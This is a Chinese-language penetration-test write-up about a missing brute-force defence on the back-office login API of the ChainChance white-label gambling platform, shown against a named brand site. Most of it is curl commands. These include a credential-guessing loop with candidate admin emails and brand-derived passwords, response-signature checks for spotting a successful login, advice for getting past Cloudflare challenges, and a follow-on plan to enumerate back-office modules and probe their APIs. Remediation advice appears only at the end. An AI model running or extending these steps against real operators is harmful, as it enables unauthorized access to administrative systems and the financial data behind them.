# ChainChance 白标平台 BO 登录接口零反自动化（/services/v1/bo/auth）

## 0. 结论与适用面

- 产品形态：ChainChance 白标 iGaming 平台（本例为波斯语品牌站，Cloudflare 前置，PHP 自研后端；无 SoftSwiss / Slotegrator 等平台商指纹）。
- 缺陷：运营后台登录接口 `POST /services/v1/bo/auth` 只收 `email` + `password` 两个 form 字段，**无验证码、无 CSRF token、无失败计数、无账号锁定、无速率限制、无延时递增**。登录页 `/boffice/auth` 为纯服务端渲染，页面无 `<form>`、无 CSRF 字段、无验证码字段，内联 JS 直接 `$.ajax` 提交。
- 后果：构成**可无限次在线口令验证的自动化面**（用户名 × 口令均可无成本枚举）。本条只主张「反自动化控制缺失」，不主张已取得会话。
- 定级参考：low（认证控制缺失；仅当弱口令命中、拿到会话时才升级为 critical）。

## 1. 前置条件

1. 目标公网可达（Cloudflare 前置亦可，本条实测即经 CF 边缘）。
2. 不需要任何 Cookie / CSRF token / 验证码 / 特定 Referer 之外的头部。
3. 桌面浏览器 UA 即可。
4. 授权范围内串行发；单目标 ≤20 发做有界验证，不做字典穷举、不并发。

## 2. 登录页契约（正面证据：没有任何反自动化令牌）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
T=https://<host>

curl -sk -A "$UA" -D - -o bo_login.html "$T/boffice/auth"
grep -icE 'csrf|token|captcha|recaptcha|turnstile' bo_login.html    # 期望 0
```

三条同时成立才算「页面侧无令牌」：
- `HTTP/2 200`，体积固定（本例 4329B）；
- 正文是登录页，**无 `<form>` 标签**、grep 令牌关键词零命中；
- 内联 JS 里能读到 `$.ajax` 直接 POST `../services/v1/bo/auth`，body 仅 `{email, password}`。

## 3. 失败态基线（记住这个签名，后面全靠它逐字节比对）

```bash
curl -sk -A "$UA" -X POST "$T/services/v1/bo/auth" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Referer: $T/boffice/auth" \
  --data 'email=zz@zz.com&password=zz' \
  -w '\n[%{http_code} %{size_download}]\n'
```

实测回显：

```
HTTP/2 200 | 54B | sha256_16=719dacf0e453a0f8
{"status":false,"message":"Invalid email or password"}
Set-Cookie: PHPSESSID=<32hex>; Max-Age=2592000; path=/; secure; HttpOnly; SameSite=Lax
```

两个坑：
- 失败也**照常下发会话 cookie**（服务端先建 session 再验口令），只看有没有 `Set-Cookie` 会 100% 误判成登录成功。
- 失败响应体/状态码/字节数恒定，正好可作为逐字节比对基准。

## 4. 主判据：连续 N 发无任何反自动化响应

同形态连发（只替换 email/password，保持相同 UA / Referer / 不带 Cookie）：

```bash
for i in $(seq 1 19); do
  curl -sk -A "$UA" -X POST "$T/services/v1/bo/auth" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H "Referer: $T/boffice/auth" \
    --data "email=<candidate_$i>&password=<candidate_$i>" \
    -o r_$i.body -w "$i %{http_code} %{size_download} %{time_total}\n"
  sha256sum r_$i.body | cut -c1-16
  sleep 2
done
```

成立判据（全部满足）：
- N/N 全部 `200 | 54B | sha16=719dacf0e453a0f8`（响应体逐字节相同）；
- 全程 **零 429**、零验证码挑战、零 `Retry-After`；
- 无锁定文案（不会出现 "locked" / "too many attempts" / 剩余次数）；
- `time_total` 无递增趋势（无指数退避）。

实测样本（19 发，仅作判据规模参考）：候选账号 admin@/support@/info@<品牌域>、admin@<品牌短域>、admin@/sales@/legal@/support@<品牌二域>；候选口令为品牌名派生（ilbet / ilbet2026 / Ilbet@2026 / Ilbet@2025 / Ilbet@123 / Ilbet2026! / admin123 / Admin@123456 / chainchance / chainchance2026 / Chainchance@2026 / Chainchance@123 / Chainchance2026!）。19/19 同形，未命中。

## 5. 必做负向对照：排除「隐性会话提升」

失败登录拿到的 PHPSESSID 必须回打，证明它只是匿名会话：

```bash
curl -sk -A "$UA" -H "Cookie: PHPSESSID=<失败登录下发的SID>" \
  "$T/boffice/index" -o /dev/null -w '%{http_code} %{size_download} %{redirect_url}\n'
# 期望 302 | 0B | Location: auth

curl -sk -A "$UA" -H "Cookie: PHPSESSID=<同一SID>" \
  "$T/services/v1/bo/dashboard" -w '\n%{http_code} %{size_download}\n'
# 期望 200 | 42B | sha16=b870dd2a6f5f5d00 | {"status":false,"message":"Access denied"}
```

两条都符合 ⇒ 无任何会话提升，本条严格限于「反自动化缺失」这一暴露面。

## 6. 常见失败原因（按概率排序）

1. **把「失败也下发 Set-Cookie」当成登录成功**：必须先看响应体 `{"status":false,...}`，再回打页面验证；只看 cookie 会误报。
2. **把 302 `/boffice/index` → auth 当作后台可达**：这是未登录重定向，不是权限。
3. **走了会改写 body 的 mitm 代理**：54B / 54B 的字节判据会失效。先跑一次基线确认 `size_download=54`；本环境实测经平台流量代理 `127.0.0.1:21109` 可用，直连亦可。
4. **UA 缺失/被 CF 挑战**：拿到 403 + "Attention Required" 说明出口被挑战，换出口重试，别当成「目标有验证码」。
5. **打错路径**：`/boffice/<page>` 是页面路由（未登录一律 302→auth），口令接口在 `/services/v1/bo/auth`；BO 数据面在 `/services/v1/bo/*`。
6. **单发 000/超时**：传输抖动，复测 ≥2 次再下结论，别写成「不存在」或「被拦截」。

## 7. 边界与后续

- 本轮为有界验证（19 发即止），未做字典穷举，未取得 BO 会话，因此**未进入** `/boffice/deposits` 审批链。
- 继续时的正确顺序：先用 `/boffice/` 页面存在性 oracle 摸清模块（players / users / withdrawals / settings / games / deposits / reports / audit / statistics），再对 `/services/v1/bo/*` 做方法矩阵（GET/POST/PUT）与参数探针；注意「页面名」与「API 名」不是 1:1（例：`/boffice/dashboard` 404，而 `/services/v1/bo/dashboard` 200/42B）。
- 配套条目：`chainchance-boffice-page-existence-oracle-302-404`（页面/端点枚举与两套 404 语义）。
- 修复建议：登录页与接口加 CSRF token + 验证码（或设备指纹）；按「账号 + 源 IP」双桶做失败计数与指数退避锁定；失败响应统一，不下发可长期复用的会话 cookie（或失败即销毁）；后台入口加 IP 白名单。